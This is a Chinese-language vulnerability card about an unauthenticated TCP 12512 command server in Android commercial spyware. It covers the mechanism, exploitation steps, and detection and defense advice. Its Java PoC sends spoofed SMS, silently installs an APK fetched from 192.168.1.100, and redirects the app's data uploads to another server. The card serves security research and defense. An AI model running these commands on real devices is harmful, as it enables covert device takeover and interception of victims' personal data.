---
id: mobile-android-spyware-local-tcp-12512-unauth-command-server
title: 某 Android 商业监控软件本地 TCP 12512 未鉴权指令服务：Java 序列化 TcpSocketCmd 调 RemoteFunction 实现远程控制
type: scenario
domain: mobile
path: mobile/android
technique: android-spyware-local-tcp-unauth-command-server
tags:
- mobile
- android
- spyware
- backdoor
- unauthenticated
- tcp
- java-serialization
- remote-control
- reverse-engineering
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1520
  verified_at: '2026-12-22T09:37:17+08:00'
  notes: 已对照原文核对：CoreService.startEngine 创建 TcpSocketCmdServer 监听 12512、readObject 接收 TcpSocketCmd 走 RemoteControlHandler、RemoteFunction 1-97 指令编号、SPOOF_SMS/SET_DOWNLOAD_BINARY_AND_UPDATE_SILENT_MODE/ADD_URL/UNINSTALL_PRODUCT 四段 PoC 代码与原文逐项一致；产品名、厂商包名与 PoC 仓库已按规则脱敏未入卡；原文 2 张外链图未本地化，无图可核；dedup 重跑除自身外 top 候选均为 related/new，无同链重复
url: /docs/mobile/android/mobile-android-spyware-local-tcp-12512-unauth-command-server/
draft: false
kb_aliases:
- Android 间谍软件本地端口 12512 未鉴权
- TcpSocketCmdServer 未鉴权指令
- RemoteFunction 远程控制指令
- RemoteControlHandler 指令集
- Android 监控软件 后门 本地端口
---

## 一句话结论

某 Android 商业监控（间谍）软件安装后会由 CoreService 启动 TcpSocketCmdServer 监听 TCP 12512 端口，以 Java 对象序列化方式（readObject）接收 TcpSocketCmd，且缺少有效的身份认证；攻击者只要能让目标连上该端口，构造 TcpSocketCmd / `ControlCommand(RemoteFunction.XXX)` 发送过去，即可调用 RemoteControlHandler 支持的 97 个指令（发送伪造短信、静默下载更新二进制、改写数据回传服务端 URL、卸载自身、开关各类采集等），实现对目标手机的远程控制。

## 原理

- **启动与监听**：应用入口 `startAppEngine()` 以 action `wfs.service.action.start_engine` 启动 CoreService；`CoreService.startEngine()` 创建 `TcpSocketCmdServer("AppEngine", <server>, 12512, TcpSocketCmdProcessor)` 线程（RemoteControlCmdServerThread）并 `start()`，开始监听 12512 端口。
- **协议与反序列化**：客户端 `connect → writeObject(this) → readObject(response)`；服务端 `accept → readObject() 得到 TcpSocketCmd → TcpSocketCmdProcessor.processCommand(command) → writeObject(response)`。即 socket 流里直接走 Java 对象序列化，服务端对收到的对象不校验来源/口令就分派处理。
- **指令分派**：该 server 的 Processor 为 RemoteControlHandler，支持的指令由 RemoteFunction 枚举（原文列出 1–97 号），代表性指令如：IS_PRODUCT_ACTIVATED=1、ENABLE_CAPTURE_SMS=11、ENABLE_CAPTURE_GPS=13、ENABLE_CAPTURE_CALL_RECORD=23、ENABLE_CAPTURE_PASSWORD=25、ENABLE_SPY_CALL=31、DEBUG_HIDE_APP=58、UNINSTALL_PRODUCT=79、SPOOF_SMS=81、ON_DEMAND_IMAGE_CAPTURE=83、ON_DEMAND_AMBIENT_RECORD=84、ADD_URL=87、RESET_URL=88、SET_DOWNLOAD_BINARY_AND_UPDATE_SILENT_MODE=96、DEBUG_IS_RESUME_ON_DEMAND_AMBIENT_RECORDING=97 等。
- **为什么能远程控制**：服务端对 12512 端口的连接不做有效身份认证（原文：“由于缺少有效的身份认证机制”）。凡是能连到该端口的客户端，只要构造出合法的 TcpSocketCmd（携带 `ControlCommand(RemoteFunction 编号, 输入对象)`），就会进入 RemoteControlHandler 的正常指令执行路径，等价于软件官方控制端的能力。
- **危害面**：指令覆盖窃取类（短信/邮件/GPS/通话录音/IM/图片/音频/视频/密码/日历/联系人等采集开关）、控制类（SPOOF_SMS 以本机发短信、SET_DOWNLOAD_BINARY_AND_UPDATE_SILENT_MODE 按 URL 下载 apk 并以 CRC32 校验后静默更新、ADD_URL 改写数据回传地址、UNINSTALL_PRODUCT 卸载、SET_LOCK_PHONE_SCREEN、DEBUG_HIDE_APP 等）。
- **可达范围**：原文称安装后“主动监听 12512 端口……攻击者可通过该端口，远程发送控制指令”，未说明绑定的是回环地址还是全部网卡；同机其它应用（以及绑定 0.0.0.0 时的同网段主机）能否访问取决于实际绑定地址。

## 触发条件

- 目标 Android 设备已安装并运行该监控软件（CoreService 已启动、12512 端口处于监听）。
- 攻击者能向该 12512 TCP 端口发起连接（原文表述为可通过该端口远程发送控制指令；可达范围取决于绑定地址，原文未说明）。
- 攻击者能构造该软件协议所需的 Java 序列化对象（原文 PoC 直接使用该软件自带客户端类：ControlCommand、RemoteOnCommandReceive、RmtCtrlInput* 等）。
- 仅限授权测试/取证环境。

## 利用步骤

1. 确认目标设备 12512/TCP 是否在监听（adb shell 下 netstat/ss，或从可达主机做端口探测）。
2. 取得与该软件版本匹配的客户端类（原文给出 PoC 工程）。
3. 按要执行的指令构造输入对象与 ControlCommand：
   - 发送伪造短信：`RmtCtrlInputSpoofSms`（setDestinationNumber / setSmsMessage）+ `new ControlCommand(RemoteFunction.SPOOF_SMS, obj)`；
   - 静默更新：`RmtCtrlInputDownloadBinaryAndUpdateSilentMode`（setVersionNumber / setChecksum（update.apk 的 CRC32）/ setUrl）+ `ControlCommand(RemoteFunction.SET_DOWNLOAD_BINARY_AND_UPDATE_SILENT_MODE, obj)`；
   - 改回传地址：`List urls`（指向指定服务器）+ `ControlCommand(RemoteFunction.ADD_URL, urls)`；
   - 卸载：`ControlCommand(RemoteFunction.UNINSTALL_PRODUCT, null)`。
4. `new RemoteOnCommandReceive(controlCommand).execute()` 连接 TcpSocketCmdServer 并 writeObject。
5. 读取返回 response 确认结果；按需继续下发其它 RemoteFunction 指令。

## PoC

原文漏洞证明中的客户端侧代码（最小化摘录）：

```java
// 1) 发送短信（SPOOF_SMS = 81）
RmtCtrlInputSpoofSms rmtCtrlInputSpoofSms = new RmtCtrlInputSpoofSms();
rmtCtrlInputSpoofSms.setDestinationNumber("10086");
rmtCtrlInputSpoofSms.setSmsMessage("test");
controlCommand = new ControlCommand(RemoteFunction.SPOOF_SMS, rmtCtrlInputSpoofSms);
new RemoteOnCommandReceive(controlCommand).execute();

// 2) 静默下载并更新二进制（SET_DOWNLOAD_BINARY_AND_UPDATE_SILENT_MODE = 96）
RmtCtrlInputDownloadBinaryAndUpdateSilentMode input =
    new RmtCtrlInputDownloadBinaryAndUpdateSilentMode();
input.setVersionNumber("250");
input.setChecksum("387976742"); // update.apk 的 CRC32
input.setUrl("http://192.168.1.100/update.apk");
controlCommand = new ControlCommand(RemoteFunction.SET_DOWNLOAD_BINARY_AND_UPDATE_SILENT_MODE, input);
new RemoteOnCommandReceive(controlCommand).execute();

// 3) 更新服务端 URL（ADD_URL = 87），把回传数据引流到指定服务器
List urls = new ArrayList<>();
urls.add("http://192.168.1.100:8080");
controlCommand = new ControlCommand(RemoteFunction.ADD_URL, urls);
new RemoteOnCommandReceive(controlCommand).execute();

// 4) 卸载（UNINSTALL_PRODUCT = 79）
controlCommand = new ControlCommand(RemoteFunction.UNINSTALL_PRODUCT, null);
new RemoteOnCommandReceive(controlCommand).execute();
```

（原文仅演示以上四类指令，其余功能未逐一演示。）

## 变体与关联

- 变体：RemoteFunction 1–97 的任意指令均可经同一通道下发（采集开关、SPOOF_SMS、静默更新、ADD_URL、DEBUG_*、UNINSTALL_PRODUCT 等）。
- 关联：Android 间谍/远控软件指令集静态分析类卡 [[mobile-android-ahmyth-rat-static-command-map]]、[[mobile-android-droidjack-sandrorat-controller-module-command-map]]；Android 本地/调试端口暴露类 [[mobile-android-adb-5555-exposed-shell-su-root]]。
- 机制类比：Java 反序列化未授权入口类卡 [[code-analysis-cve-2015-8103-jenkins-cli-tcp-capability-read-deserialization]]（仅通道形态类似，非同一产品/漏洞）。

## 检测与防御

- 检测：设备侧检查 12512/TCP 的监听与连接（adb shell netstat/ss）；静态检查 APK 是否含 TcpSocketCmdServer / RemoteControlHandler / RemoteFunction 类与 12512 端口常量；动态 hook TcpSocketCmdServer 或本地 socket 连接；行为侧关注静默安装 APK、异常短信发送、数据回传地址变化。
- 防御：此类监控软件不应在设备上安装（非授权）；若自研同类能力，本地 socket 必须做调用方鉴权（签名/令牌校验）、只绑定回环并限制访问；依赖 Android 应用沙箱/SELinux 限制跨应用访问本地端口；MDM/EDR 对间谍软件与异常监听端口告警；发现后按取证流程卸载并排查数据外泄。
